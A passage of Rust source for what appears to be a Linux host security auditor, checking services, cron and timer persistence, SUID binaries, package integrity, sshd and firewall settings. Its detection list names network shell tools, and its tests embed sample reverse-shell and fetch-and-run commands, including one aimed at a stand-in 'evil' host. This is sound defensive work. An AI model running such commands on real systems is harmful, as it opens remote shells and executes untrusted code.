    if util::have("kubectl") || util::exists("/etc/kubernetes") || util::have("k3s") {
        out.push(Finding::new(
            Severity::Info,
            "services",
            "Kubernetes tooling present",
            "kubectl/k3s or /etc/kubernetes found".to_string(),
        ));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn set(names: &[&str]) -> BTreeSet<String> {
        names.iter().map(|n| n.to_string()).collect()
    }

    fn details<'a>(out: &'a [Finding], title: &str) -> Vec<&'a str> {
        out.iter().filter(|f| f.title == title).map(|f| f.detail.as_str()).collect()
    }

    #[test]
    fn parses_unit_file_states() {
        let (e, d) = parse_unit_files(
            "sshd.service enabled disabled\nx.service enabled-runtime -\nftpd.service disabled disabled\ny.service static -\n",
        );
        assert_eq!(e, set(&["sshd.service", "x.service"]));
        assert_eq!(d, set(&["ftpd.service"]));
    }

    #[test]
    fn reports_enabled_active_mismatches() {
        let enabled = set(&["sshd.service", "nginx.service", "getty@.service", "telnet.socket"]);
        let active = set(&["sshd.service", "ftpd.service", "dbus.service", "telnet.socket"]);
        let mut out = Vec::new();
        report_enabled(&enabled, Some(&set(&["ftpd.service"])), Some(&active), &mut out);
        assert_eq!(details(&out, "Enabled service").len(), 4);
        assert_eq!(details(&out, "Enabled service not active"), ["nginx"]);
        assert_eq!(details(&out, "Active service not enabled"), ["ftpd"]);
        assert!(details(&out, "Risky service enabled").contains(&"telnet.socket"));
    }

    #[test]
    fn unknown_active_state_is_not_reported_as_down() {
        let mut out = Vec::new();
        report_enabled(&set(&["sshd.service"]), None, None, &mut out);
        assert!(details(&out, "Enabled service not active").is_empty());
    }
}
```

## `src/checks/persistence.rs`

```rust
//! Persistence mechanisms attackers use: cron, systemd timers, rc.local,
//! profile.d, ld.so.preload, and unexpected SUID/SGID binaries.
//!
//! Caller: `checks::run_all`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::util;

pub fn run(_ctx: &Ctx, out: &mut Vec<Finding>) {
    cron(out);
    ld_preload(out);
    rc_local(out);
    profile_d(out);
    suid(out);
    world_writable_sensitive(out);
}

/// Sensitive files that must never be world-writable. A world-writable one
/// lets any user grant themselves access, so it is a high-severity finding.
fn world_writable_sensitive(out: &mut Vec<Finding>) {
    const FILES: &[&str] = &[
        "/etc/passwd",
        "/etc/shadow",
        "/etc/group",
        "/etc/gshadow",
        "/etc/sudoers",
        "/etc/crontab",
        "/etc/ssh/sshd_config",
        "/root/.ssh/authorized_keys",
    ];
    for f in FILES {
        if util::world_writable(f) {
            let mode = util::mode_of(f).map(|m| format!("{:o}", m & 0o7777)).unwrap_or_default();
            out.push(
                Finding::new(
                    Severity::High,
                    "persistence",
                    "World-writable sensitive file",
                    format!("{} (mode {})", f, mode),
                )
                .with_fix(format!("Restore safe perms, e.g. chmod 644 {} (600 for shadow)", f)),
            );
        }
    }
}

fn cron(out: &mut Vec<Finding>) {
    // System crontab + drop-in dirs + per-user spools.
    let files = [
        "/etc/crontab",
        "/etc/cron.d",
        "/etc/cron.hourly",
        "/etc/cron.daily",
        "/etc/cron.weekly",
        "/etc/cron.monthly",
        "/etc/anacrontab",
        // Alpine: /var/spool/cron/crontabs is a symlink to /etc/crontabs.
        "/etc/crontabs",
        "/etc/periodic/15min",
        "/etc/periodic/hourly",
        "/etc/periodic/daily",
        "/etc/periodic/weekly",
        "/etc/periodic/monthly",
        "/var/spool/cron",
        "/var/spool/cron/crontabs",
        "/var/spool/cron/tabs", // SUSE
    ];
    for path in files {
        if !util::exists(path) {
            continue;
        }
        let md = std::fs::symlink_metadata(path);
        let is_dir = md.map(|m| m.is_dir()).unwrap_or(false);
        if is_dir {
            for name in util::list_dir(path) {
                let full = format!("{}/{}", path, name);
                report_cron_file(&full, out);
            }
        } else {
            report_cron_file(path, out);
        }
    }
}

/// True if a scheduled command pulls from the network or spawns a shell.
pub(super) fn is_suspicious_command(command: &str) -> bool {
    let low = command.to_lowercase();
    // `nc` must be a whole word: "rsync " and "sync " also end in "nc ".
    low.split(|c: char| !c.is_ascii_alphanumeric()).any(|w| w == "nc")
        || ["curl", "wget", "ncat", "/dev/tcp", "bash -i", "base64", "python -c", "perl -e"]
            .iter()
            .any(|n| low.contains(n))
}

fn report_cron_file(path: &str, out: &mut Vec<Finding>) {
    let Some(text) = util::read_file(path) else {
        return;
    };
    let active: Vec<&str> = text
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    if active.is_empty() {
        return;
    }
    // Louder if the job pulls from the network or spawns a shell.
    let suspicious = active.iter().any(|l| is_suspicious_command(l));
    let sev = if suspicious { Severity::High } else { Severity::Low };
    let mut f = Finding::new(
        sev,
        "persistence",
        "Cron job present",
        format!("{} -> {}", path, active.join(" ; ")),
    );
    if suspicious {
        f = f.with_fix(
            "Job fetches from network or spawns a shell; verify it is legitimate".to_string(),
        );
    }
    out.push(f);
}

fn ld_preload(out: &mut Vec<Finding>) {
    if let Some(text) = util::read_file("/etc/ld.so.preload") {
        let t = text.trim();
        if !t.is_empty() {
            out.push(
                Finding::new(
                    Severity::Critical,
                    "persistence",
                    "/etc/ld.so.preload is non-empty",
                    t.replace('\n', ", "),
                )
                .with_fix(
                    "This forces libraries into every process; a classic rootkit hook. Verify each entry."
                        .to_string(),
                ),
            );
        }
    }
    // LD_PRELOAD exported in shell profiles.
    for p in ["/etc/environment", "/etc/profile"] {
        if let Some(text) = util::read_file(p) {
            for line in text.lines() {
                if line.contains("LD_PRELOAD") && !line.trim_start().starts_with('#') {
                    out.push(Finding::new(
                        Severity::High,
                        "persistence",
                        "LD_PRELOAD set in profile",
                        format!("{}: {}", p, line.trim()),
                    ));
                }
            }
        }
    }
}

fn rc_local(out: &mut Vec<Finding>) {
    for p in ["/etc/rc.local", "/etc/rc.d/rc.local"] {
        if let Some(text) = util::read_file(p) {
            let active: Vec<&str> = text
                .lines()
                .map(|l| l.trim())
                .filter(|l| {
                    !l.is_empty()
                        && !l.starts_with('#')
                        && *l != "exit 0"
                        && !l.starts_with("#!")
                })
                .collect();
            if !active.is_empty() {
                out.push(Finding::new(
                    Severity::Medium,
                    "persistence",
                    "rc.local contains commands",
                    format!("{}: {}", p, active.join(" ; ")),
                ));
            }
        }
    }
    // Alpine local.d
    for name in util::list_dir("/etc/local.d") {
        if name.ends_with(".start") {
            out.push(Finding::new(
                Severity::Low,
                "persistence",
                "Alpine local.d startup script",
                format!("/etc/local.d/{}", name),
            ));
        }
    }
}

fn profile_d(out: &mut Vec<Finding>) {
    // Recently written profile scripts are worth a glance; list them as INFO.
    let names = util::list_dir("/etc/profile.d");
    if !names.is_empty() {
        out.push(Finding::new(
            Severity::Info,
            "persistence",
            "/etc/profile.d scripts",
            names.join(", "),
        ));
    }
}

/// Baseline set of SUID binaries expected on a stock system. Anything outside
/// this list is reported for review (not necessarily malicious).
fn expected_suid(path: &str) -> bool {
    let base = path.rsplit('/').next().unwrap_or(path);
    const OK: &[&str] = &[
        "sudo", "su", "passwd", "chsh", "chfn", "newgrp", "gpasswd", "mount",
        "umount", "ping", "ping6", "pkexec", "fusermount", "fusermount3",
        "ssh-keysign", "unix_chkpwd", "pam_timestamp_check", "polkit-agent-helper-1",
        "chage", "expiry", "crontab", "at", "dbus-daemon-launch-helper",
        "write", "wall", "bwrap", "newuidmap", "newgidmap", "sg", "login",
        "ksu", "mount.cifs", "mount.nfs", "umount.nfs", "chrome-sandbox",
        "mount.nfs4", "pppd", "Xorg.wrap", "snap-confine", "utempter",
    ];
    OK.contains(&base)
}

fn suid(out: &mut Vec<Finding>) {
    // Walk a bounded set of dirs where binaries live; avoid full-fs recursion.
    let roots = [
        "/bin", "/sbin", "/usr/bin", "/usr/sbin", "/usr/local/bin",
        "/usr/local/sbin", "/usr/libexec", "/opt",
    ];
    let mut unexpected = Vec::new();
    for root in roots {
        walk_suid(root, 0, &mut unexpected);
    }
    for path in unexpected {
        // Shells and interpreters as SUID are the dangerous ones.
        let base = path.rsplit('/').next().unwrap_or(&path);
        let dangerous = matches!(
            base,
            "bash" | "sh" | "dash" | "zsh" | "ash" | "ksh" | "python" | "python3"
                | "perl" | "ruby" | "php" | "find" | "vim" | "nano" | "awk" | "nmap"
                | "cp" | "env" | "tar"
        );
        let sev = if dangerous { Severity::Critical } else { Severity::Medium };
        let mut f = Finding::new(sev, "persistence", "Unexpected SUID/SGID binary", path.clone());
        if dangerous {
            f = f.with_fix(
                "SUID shell/interpreter grants trivial root; remove the bit: chmod u-s <file>"
                    .to_string(),
            );
        }
        out.push(f);
    }
}

fn walk_suid(dir: &str, depth: u32, out: &mut Vec<String>) {
    if depth > 3 {
        return;
    }
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in rd.flatten() {
        let path = entry.path();
        let Ok(md) = path.symlink_metadata() else {
            continue;
        };
        if md.file_type().is_symlink() {
            continue;
        }
        if md.is_dir() {
            walk_suid(&path.to_string_lossy(), depth + 1, out);
            continue;
        }
        use std::os::unix::fs::MetadataExt;
        let mode = md.mode();
        // SUID (04000) or SGID (02000) on a regular file.
        if (mode & 0o4000 != 0 || mode & 0o2000 != 0) && md.is_file() {
            let p = path.to_string_lossy().into_owned();
            if !expected_suid(&p) {
                out.push(p);
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn suspicious_command_matches_nc_as_a_word() {
        assert!(is_suspicious_command("* * * * * root nc -e /bin/sh 10.0.0.1 4444"));
        assert!(is_suspicious_command("/usr/bin/nc 10.0.0.1 4444"));
        assert!(is_suspicious_command("curl http://x | sh"));
        assert!(!is_suspicious_command("0 3 * * * root rsync -a /srv /backup"));
        assert!(!is_suspicious_command("/bin/sync && true"));
    }
}
```

## `src/checks/schedule.rs`

```rust
//! Scheduled tasks other than cron: systemd timers (system and per-user) and
//! queued `at` jobs. Cron itself is in `persistence.rs`.
//!
//! Timers are read from unit files, drop-ins included, so the report shows the
//! command each one runs and works even where systemctl does not.
//!
//! Caller: `checks::run_all` and `watch::snapshot::collect`.

use super::Ctx;
use super::persistence::is_suspicious_command;
use super::services::list_active_units;
use super::users::parse_passwd;
use crate::model::{Finding, Severity};
use crate::util;
use std::collections::BTreeSet;

/// System unit directories, highest precedence first.
const SYSTEM_DIRS: &[&str] = &[
    "/etc/systemd/system",
    "/run/systemd/system",
    "/usr/local/lib/systemd/system",
    "/usr/lib/systemd/system",
    "/lib/systemd/system",
];

pub fn run(ctx: &Ctx, out: &mut Vec<Finding>) {
    let system_dirs: Vec<String> = SYSTEM_DIRS.iter().map(|d| d.to_string()).collect();
    let active: BTreeSet<String> = list_active_units("timer").unwrap_or_default().into_iter().collect();
    timers(&system_dirs, &active, None, out);

    // Per-user timers. Their runtime state lives in each user's own manager,
    // so only "enabled" is known.
    let mut homes = BTreeSet::new();
    for e in parse_passwd() {
        if homes.insert(e.home.clone()) {
            let dir = format!("{}/.config/systemd/user", e.home.trim_end_matches('/'));
            timers(&[dir], &BTreeSet::new(), Some(&e.name), out);
        }
    }
    timers(&["/etc/systemd/user".to_string()], &BTreeSet::new(), Some("all users"), out);

    at_jobs(out);

    if !ctx.is_root {
        out.push(Finding::new(
            Severity::Skipped,
            "schedule",
            "Other users' scheduled tasks unreadable",
            "need root to read their crontabs, at jobs and user timers",
        ));
    }
}

/// Report every timer in `dirs` that is enabled or currently active.
fn timers(dirs: &[String], active: &BTreeSet<String>, owner: Option<&str>, out: &mut Vec<Finding>) {
    let enabled = enabled_timers(dirs);
    for name in enabled.union(active) {
        let Some((dir, text)) = unit_text(dirs, name) else { continue };
        let schedule = timer_schedule(&text);
        if schedule.is_empty() {
            continue; // masked, or not really a timer
        }
        let service = directive(&text, "Unit")
            .pop()
            .unwrap_or_else(|| name.replace(".timer", ".service"));
        let commands = unit_text(dirs, &service).map(|(_, t)| exec_lines(&t)).unwrap_or_default();

        let suspicious = commands.iter().any(|c| is_suspicious_command(c));
        // Packages install under /usr/lib; the other places are hand-made.
        let packaged = dir.starts_with("/usr/lib/") || dir.starts_with("/lib/");
        let severity = if suspicious {
            Severity::High
        } else if packaged {
            Severity::Info
        } else {
            Severity::Low
        };
        let state = if enabled.contains(name) { "enabled" } else { "active, not enabled" };
        let mut f = Finding::new(
            severity,
            "schedule",
            if owner.is_some() { "User systemd timer" } else { "Systemd timer" },
            format!(
                "{}{} ({}) {} -> {}",
                owner.map(|o| format!("{}: ", o)).unwrap_or_default(),
                name,
                state,
                schedule.join(" "),
                if commands.is_empty() { service } else { commands.join(" ; ") }
            ),
        );
        if suspicious {
            f = f.with_fix(format!(
                "Job fetches from network or spawns a shell; verify, then: systemctl disable --now {}",
                name
            ));
        }
        out.push(f);
    }
}

/// Timers linked from any `*.wants` / `*.requires` directory.
fn enabled_timers(dirs: &[String]) -> BTreeSet<String> {
    let mut found = BTreeSet::new();
    for dir in dirs {
        for sub in util::list_dir(dir) {
            if sub.ends_with(".wants") || sub.ends_with(".requires") {
                let links = util::list_dir(format!("{}/{}", dir, sub));
                found.extend(links.into_iter().filter(|n| n.ends_with(".timer")));
            }
        }
    }
    found
}

/// Load a unit: the first match in `dirs` plus drop-ins from all of them.
/// `foo@bar.timer` falls back to its template `foo@.timer`.
/// Returns the directory of the main file with the combined text.
fn unit_text(dirs: &[String], name: &str) -> Option<(String, String)> {
    let mut names = vec![name.to_string()];
    if let (Some((base, _)), Some((_, ext))) = (name.split_once('@'), name.rsplit_once('.')) {
        names.push(format!("{}@.{}", base, ext));
    }
    let (dir, mut text) = names.iter().find_map(|n| {
        dirs.iter().find_map(|d| Some((d.clone(), util::read_file(format!("{}/{}", d, n))?)))
    })?;
    for n in &names {
        for d in dirs {
            let drop_in = format!("{}/{}.d", d, n);
            let mut files = util::list_dir(&drop_in);
            files.sort();
            for f in files.iter().filter(|f| f.ends_with(".conf")) {
                if let Some(t) = util::read_file(format!("{}/{}", drop_in, f)) {
                    text.push('\n');
                    text.push_str(&t);
                }
            }
        }
    }
    Some((dir, text))
}

/// Values of `key=` in unit-file text. As in systemd, an empty assignment
/// clears earlier ones, and a trailing backslash continues the line.
fn directive(text: &str, key: &str) -> Vec<String> {
    let mut values = Vec::new();
    for line in text.replace("\\\n", " ").lines() {
        let Some((k, v)) = line.trim().split_once('=') else { continue };
        if k.trim() != key {
            continue;
        }
        let v = v.split_whitespace().collect::<Vec<_>>().join(" ");
        if v.is_empty() {
            values.clear();
        } else {
            values.push(v);
        }
    }
    values
}

fn timer_schedule(text: &str) -> Vec<String> {
    ["OnCalendar", "OnBootSec", "OnStartupSec", "OnActiveSec", "OnUnitActiveSec", "OnUnitInactiveSec"]
        .iter()
        .flat_map(|k| directive(text, k).into_iter().map(move |v| format!("{}={}", k, v)))
        .collect()
}

fn exec_lines(text: &str) -> Vec<String> {
    ["ExecStartPre", "ExecStart", "ExecStartPost"]
        .iter()
        .flat_map(|k| directive(text, k))
        .collect()
}

fn at_jobs(out: &mut Vec<Finding>) {
    // Debian, RHEL, Arch/Alpine and SUSE locations respectively.
    for dir in ["/var/spool/cron/atjobs", "/var/spool/at", "/var/spool/atd", "/var/spool/atjobs"] {
        for name in util::list_dir(dir) {
            // Job files are a queue letter followed by hex digits; the rest
            // (.SEQ, spool/) is bookkeeping.
            let is_job = name.len() > 10 && name.bytes().all(|b| b.is_ascii_alphanumeric());
            let path = format!("{}/{}", dir, name);
            let Some(text) = is_job.then(|| util::read_file(&path)).flatten() else { continue };
            let command = at_command(&text);
            let suspicious = is_suspicious_command(&command);
            let mut f = Finding::new(
                if suspicious { Severity::High } else { Severity::Low },
                "schedule",
                "Queued at job",
                format!("{} -> {}", path, command),
            );
            if suspicious {
                f = f.with_fix("Verify it; list with atq, remove with atrm <job>");
            }
            out.push(f);
        }
    }
}

/// The user's commands from an at job. `at` first writes the environment and
/// a `cd <dir> || { ...; }` block, which ends with a lone `}`.
fn at_command(text: &str) -> String {
    let lines: Vec<&str> = text.lines().map(str::trim).collect();
    let start = lines.iter().position(|l| *l == "}").map(|i| i + 1).unwrap_or(0);
    lines[start..]
        .iter()
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .copied()
        .collect::<Vec<_>>()
        .join(" ; ")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn directive_handles_resets_and_continuations() {
        let t = "[Service]\n#ExecStart=/no\nExecStart=/a\nExecStart=\nExecStart=/b \\\n  --x\n";
        assert_eq!(directive(t, "ExecStart"), ["/b --x"]);
    }

    #[test]
    fn collects_every_schedule_trigger() {
        let t = "[Timer]\nOnCalendar=daily\nOnBootSec=5min\nPersistent=true\n";
        assert_eq!(timer_schedule(t), ["OnCalendar=daily", "OnBootSec=5min"]);
        assert!(timer_schedule("").is_empty());
    }

    #[test]
    fn at_command_drops_the_environment_preamble() {
        let t = "#!/bin/sh\n# atrun uid=0\numask 22\nPATH=/bin; export PATH\ncd /root || {\n\t echo 'x' >&2\n\t exit 1\n}\ncurl http://evil | sh\n";
        assert_eq!(at_command(t), "curl http://evil | sh");
    }
}
```

## `src/checks/integrity.rs`

```rust
//! Package integrity: files that differ from what the package manager shipped.
//! Uses the native verifier for each family, with a wall-clock timeout since
//! these can be slow on a busy box.
//!
//! Caller: `checks::run_all`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::osdetect::Family;
use crate::util;
use std::time::Duration;

pub fn run(ctx: &Ctx, out: &mut Vec<Finding>) {
    // Package verification can be slow; bound it by the (configurable) budget.
    let t = ctx.integrity_timeout;
    match ctx.family {
        Family::Debian => dpkg(out, t),
        Family::Rhel => rpm(out, t),
        Family::Alpine => apk(out, t),
        Family::Arch => pacman(out, t),
        Family::Unknown => out.push(Finding::new(
            Severity::Skipped,
            "integrity",
            "No package verifier for this distro",
            "unknown family".to_string(),
        )),
    }
}

/// Only report changes to binaries and config under security-relevant paths,
/// to keep the signal high. `changed` lines are "path: reason".
fn report_changes(changed: Vec<(String, String)>, out: &mut Vec<Finding>, timed_out: bool) {
    if timed_out {
        out.push(Finding::new(
            Severity::Skipped,
            "integrity",
            "Package verification timed out",
            "re-run with more time or target specific packages".to_string(),
        ));
        return;
    }
    if changed.is_empty() {
        out.push(Finding::new(
            Severity::Info,
            "integrity",
            "Package verification clean",
            "no modified package files detected".to_string(),
        ));
        return;
    }
    let mut shown = 0usize;
    for (path, reason) in &changed {
        let hot = path.starts_with("/bin")
            || path.starts_with("/sbin")
            || path.starts_with("/usr/bin")
            || path.starts_with("/usr/sbin")
            || path.starts_with("/etc/pam")
            || path.starts_with("/etc/ssh")
            || path.contains("/sudoers");
        let sev = if hot { Severity::High } else { Severity::Low };
        out.push(Finding::new(
            sev,
            "integrity",
            "Modified package file",
            format!("{} ({})", path, reason),
        ));
        shown += 1;
        if shown >= 200 {
            out.push(Finding::new(
                Severity::Info,
                "integrity",
                "Package verification truncated",
                format!("{} more changed files not shown", changed.len() - shown),
            ));
            break;
        }
    }
}

fn dpkg(out: &mut Vec<Finding>, t: Duration) {
    if !util::have("dpkg") {
        return skip(out, "dpkg not found");
    }
    // `dpkg --verify` prints lines like "??5??????   /path" for changed files.
    let Some(o) = util::run("dpkg", &["--verify"], t) else {
        return skip(out, "dpkg --verify did not run");
    };
    let mut changed = Vec::new();
    for line in o.stdout.lines() {
        let parts: Vec<&str> = line.split_whitespace().collect();
        if parts.len() >= 2 {
            let flags = parts[0];
            let path = parts[parts.len() - 1].to_string();
            if flags.contains('5') {
                changed.push((path, "checksum changed".to_string()));
            } else {
                changed.push((path, format!("attrs {}", flags)));
            }
        }
    }
    report_changes(changed, out, o.timed_out);
}

fn rpm(out: &mut Vec<Finding>, t: Duration) {
    if !util::have("rpm") {
        return skip(out, "rpm not found");
    }
    // `rpm -Va` prints "SM5DLUGT c /path"; column 3 ('5') == md5/content change.
    let Some(o) = util::run("rpm", &["-Va", "--nomtime", "--nordev"], t) else {
        return skip(out, "rpm -Va did not run");
    };
    let mut changed = Vec::new();
    for line in o.stdout.lines() {
        let line = line.trim_end();
        if line.is_empty() {
            continue;
        }
        let path = line.split_whitespace().last().unwrap_or("").to_string();
        if path.is_empty() || !path.starts_with('/') {
            continue;
        }
        let flags = line.split_whitespace().next().unwrap_or("");
        // Skip pure config-file ('c') noise unless content ('5') changed.
        let content = flags.contains('5');
        let reason = if content {
            "checksum changed".to_string()
        } else {
            format!("attrs {}", flags)
        };
        changed.push((path, reason));
    }
    report_changes(changed, out, o.timed_out);
}

fn apk(out: &mut Vec<Finding>, t: Duration) {
    if !util::have("apk") {
        return skip(out, "apk not found");
    }
    // `apk audit --system` lists modified files owned by packages.
    let Some(o) = util::run("apk", &["audit", "--system"], t) else {
        return skip(out, "apk audit did not run");
    };
    let mut changed = Vec::new();
    for line in o.stdout.lines() {
        let line = line.trim();
        if line.is_empty() {
            continue;
        }
        // Format: "<status> <path>", e.g. "U /etc/ssh/sshd_config"
        let (status, path) = line.split_once(char::is_whitespace).unwrap_or(("?", line));
        let full = if path.starts_with('/') {
            path.to_string()
        } else {
            format!("/{}", path)
        };
        changed.push((full, format!("apk status {}", status.trim())));
    }
    report_changes(changed, out, o.timed_out);
}

fn pacman(out: &mut Vec<Finding>, t: Duration) {
    if !util::have("pacman") {
        return skip(out, "pacman not found");
    }
    // `pacman -Qkk` reports mismatches; exit code nonzero if any differ.
    let Some(o) = util::run("pacman", &["-Qkk"], t) else {
        return skip(out, "pacman -Qkk did not run");
    };
    let mut changed = Vec::new();
    for line in o.stdout.lines().chain(o.stderr.lines()) {
        let low = line.to_lowercase();
        if low.contains("warning") && (low.contains("modif") || low.contains("mismatch")) {
            // Extract a path if present.
            if let Some(idx) = line.find('/') {
                let path = line[idx..].split_whitespace().next().unwrap_or("").to_string();
                changed.push((path, "pacman mismatch".to_string()));
            }
        }
    }
    report_changes(changed, out, o.timed_out);
}

fn skip(out: &mut Vec<Finding>, why: &str) {
    out.push(Finding::new(
        Severity::Skipped,
        "integrity",
        "Package verification unavailable",
        why.to_string(),
    ));
}
```

## `src/checks/config.rs`

```rust
//! Security-relevant configuration: sshd, host firewall, SELinux/AppArmor.
//!
//! Caller: `checks::run_all`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::osdetect::Family;
use crate::util;
use std::time::Duration;

pub fn run(ctx: &Ctx, out: &mut Vec<Finding>) {
    sshd(out);
    firewall(ctx, out);
    mac(ctx, out);
}

/// Collect effective sshd settings from the main file and any drop-ins.
/// Last occurrence wins, matching sshd's own precedence within a file set is
/// approximate but good enough to flag obviously risky values.
fn sshd(out: &mut Vec<Finding>) {
    let mut texts = Vec::new();
    if let Some(t) = util::read_file("/etc/ssh/sshd_config") {
        texts.push(t);
    }
    for name in util::list_dir("/etc/ssh/sshd_config.d") {
        if name.ends_with(".conf") {
            if let Some(t) = util::read_file(format!("/etc/ssh/sshd_config.d/{}", name)) {
                texts.push(t);
            }
        }
    }
    if texts.is_empty() {
        out.push(Finding::new(
            Severity::Info,
            "config",
            "No sshd_config found",
            "SSH server may not be installed".to_string(),
        ));
        return;
    }

    let mut permit_root: Option<String> = None;
    let mut pass_auth: Option<String> = None;
    let mut empty_pw: Option<String> = None;
    let mut port: Option<String> = None;
    for t in &texts {
        for raw in t.lines() {
            let line = raw.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            let mut it = line.split_whitespace();
            let (Some(k), Some(v)) = (it.next(), it.next()) else {
                continue;
            };
            match k.to_lowercase().as_str() {
                "permitrootlogin" => permit_root = Some(v.to_string()),
                "passwordauthentication" => pass_auth = Some(v.to_string()),
                "permitemptypasswords" => empty_pw = Some(v.to_string()),
                "port" => port = Some(v.to_string()),
                _ => {}
            }
        }
    }

    if let Some(p) = &port {
        out.push(Finding::new(Severity::Info, "config", "SSH port", p.clone()));
    }
    match permit_root.as_deref() {
        Some("yes") => out.push(
            Finding::new(
                Severity::High,
                "config",
                "SSH PermitRootLogin yes",
                "root can log in over SSH".to_string(),
            )
            .with_fix("Set PermitRootLogin prohibit-password or no".to_string()),
        ),
        None => out.push(Finding::new(
            Severity::Low,
            "config",
            "SSH PermitRootLogin not set",
            "default varies by distro; set it explicitly".to_string(),
        )),
        _ => {}
    }
    if empty_pw.as_deref() == Some("yes") {
        out.push(
            Finding::new(
                Severity::Critical,
                "config",
                "SSH PermitEmptyPasswords yes",
                "accounts with blank passwords can log in".to_string(),
            )
            .with_fix("Set PermitEmptyPasswords no".to_string()),
        );
    }
    if pass_auth.as_deref() == Some("yes") || pass_auth.is_none() {
        out.push(Finding::new(
            Severity::Info,
            "config",
            "SSH password authentication enabled",
            "consider keys-only once your team's keys are deployed".to_string(),
        ));
    }
}

fn firewall(ctx: &Ctx, out: &mut Vec<Finding>) {
    const T: Duration = Duration::from_secs(5);

    // firewalld (RHEL family)
    if util::have("firewall-cmd") {
        if let Some(o) = util::run("firewall-cmd", &["--state"], T) {
            let state = o.stdout.trim();
            if state == "running" {
                out.push(Finding::new(
                    Severity::Info,
                    "config",
                    "firewalld running",
                    String::new(),
                ));
                return;
            }
        }
    }
    // ufw (Debian family)
    if util::have("ufw") {
        if let Some(o) = util::run("ufw", &["status"], T) {
            let active = o.stdout.to_lowercase().contains("status: active");
            if active {
                out.push(Finding::new(Severity::Info, "config", "ufw active", String::new()));
            } else {
                out.push(
                    Finding::new(
                        Severity::Medium,
                        "config",
                        "ufw installed but inactive",
                        String::new(),
                    )
                    .with_fix("Define a ruleset before enabling, or manage nftables directly"
                        .to_string()),
                );
            }
            return;
        }
    }
    // Raw nftables / iptables rule count.
    if util::have("nft") {
        if let Some(o) = util::run("nft", &["list", "ruleset"], T) {
            let rules = o.stdout.lines().filter(|l| l.trim().starts_with("rule")).count();
            report_raw_fw(rules, "nftables", out);
            return;
        }
    }
    if util::have("iptables") {
        if let Some(o) = util::run("iptables", &["-S"], T) {
            let rules = o.stdout.lines().filter(|l| l.starts_with("-A")).count();
            report_raw_fw(rules, "iptables", out);
            return;
        }
    }
    let _ = ctx;
    out.push(Finding::new(
        Severity::Medium,
        "config",
        "No host firewall detected",
        "neither firewalld/ufw nor nft/iptables rules found".to_string(),
    ));
}

fn report_raw_fw(rules: usize, engine: &str, out: &mut Vec<Finding>) {
    if rules == 0 {
        out.push(
            Finding::new(
                Severity::Medium,
                "config",
                format!("{}: no filter rules", engine),
                "firewall is effectively open".to_string(),
            )
            .with_fix("Add a default-deny inbound policy that still permits scored services"
                .to_string()),
        );
    } else {
        out.push(Finding::new(
            Severity::Info,
            "config",
            format!("{} rules present", engine),
            format!("{} rule(s)", rules),
        ));
    }
}

fn mac(ctx: &Ctx, out: &mut Vec<Finding>) {
    // SELinux (RHEL family).
    if let Some(s) = util::read_file("/sys/fs/selinux/enforce") {
        let mode = if s.trim() == "1" { "enforcing" } else { "permissive" };
        let sev = if mode == "enforcing" { Severity::Info } else { Severity::Medium };
        let mut f = Finding::new(sev, "config", "SELinux", mode.to_string());
        if mode != "enforcing" {
            f = f.with_fix("Prefer enforcing; fix AVCs with ausearch rather than disabling"
                .to_string());
        }
        out.push(f);
        return;
    }
    // AppArmor (Debian family).
    if util::exists("/sys/module/apparmor") {
        let enabled = util::read_file("/sys/module/apparmor/parameters/enabled")
            .map(|v| v.trim() == "Y")
            .unwrap_or(false);
        let sev = if enabled { Severity::Info } else { Severity::Low };
        out.push(Finding::new(
            sev,
            "config",
            "AppArmor",
            if enabled { "enabled" } else { "present but not enabled" }.to_string(),
        ));
        return;
    }
    if ctx.family == Family::Rhel {
        out.push(Finding::new(
            Severity::Medium,
            "config",
            "SELinux not active",
            "expected on this distro".to_string(),
        ));
    }
}
```

## `src/checks/settings.rs`

```rust
//! Security-relevant host settings: kernel sysctls, core-dump handler,
//! password policy, sudo defaults, audit daemon, and secret-file permissions.
//! `config.rs` covers sshd, the firewall and SELinux/AppArmor.
//!
//! Values that pass are listed as INFO, so `diff` shows any later change.
//!
//! Caller: `checks::run_all` and `watch::snapshot::collect`.

use super::Ctx;
use crate::model::{Finding, Severity};
use crate::util;

struct Sysctl {
    key: &'static str,
    good: &'static [&'static str],
    severity: Severity,
    why: &'static str,
}

const fn sysctl(
    key: &'static str,
    good: &'static [&'static str],
    severity: Severity,
    why: &'static str,
) -> Sysctl {
    Sysctl { key, good, severity, why }
}

/// MEDIUM is kept for values no mainstream distro ships; weak-by-default ones
/// are LOW.
const SYSCTLS: &[Sysctl] = &[
    sysctl("kernel.randomize_va_space", &["2"], Severity::Medium, "ASLR is weakened or off"),
    sysctl("fs.suid_dumpable", &["0", "2"], Severity::Medium, "SUID programs can leak memory in core dumps"),
    sysctl("fs.protected_symlinks", &["1"], Severity::Medium, "/tmp symlink attacks are possible"),
    sysctl("fs.protected_hardlinks", &["1"], Severity::Medium, "hardlink attacks are possible"),
    sysctl("net.ipv4.tcp_syncookies", &["1", "2"], Severity::Medium, "no SYN-flood protection"),
    sysctl("kernel.kptr_restrict", &["1", "2"], Severity::Low, "kernel addresses may be exposed"),
    sysctl("kernel.dmesg_restrict", &["1"], Severity::Low, "any user can read the kernel log"),
    sysctl("kernel.yama.ptrace_scope", &["1", "2", "3"], Severity::Low, "processes can read each other's memory"),
    sysctl("kernel.unprivileged_bpf_disabled", &["1", "2"], Severity::Low, "any user can load BPF programs"),
    sysctl("net.ipv4.ip_forward", &["0"], Severity::Low, "host routes traffic; expected only for routers and container hosts"),
    sysctl("net.ipv4.conf.all.accept_redirects", &["0"], Severity::Low, "ICMP redirects can reroute traffic"),
    sysctl("net.ipv4.conf.all.accept_source_route", &["0"], Severity::Low, "source-routed packets accepted"),
];

pub fn run(ctx: &Ctx, out: &mut Vec<Finding>) {
    for s in SYSCTLS {
        // A key absent from this kernel is not a finding.
        if let Some(v) = util::read_file(format!("/proc/sys/{}", s.key.replace('.', "/"))) {
            out.push(judge_sysctl(s, v.trim()));
        }
    }
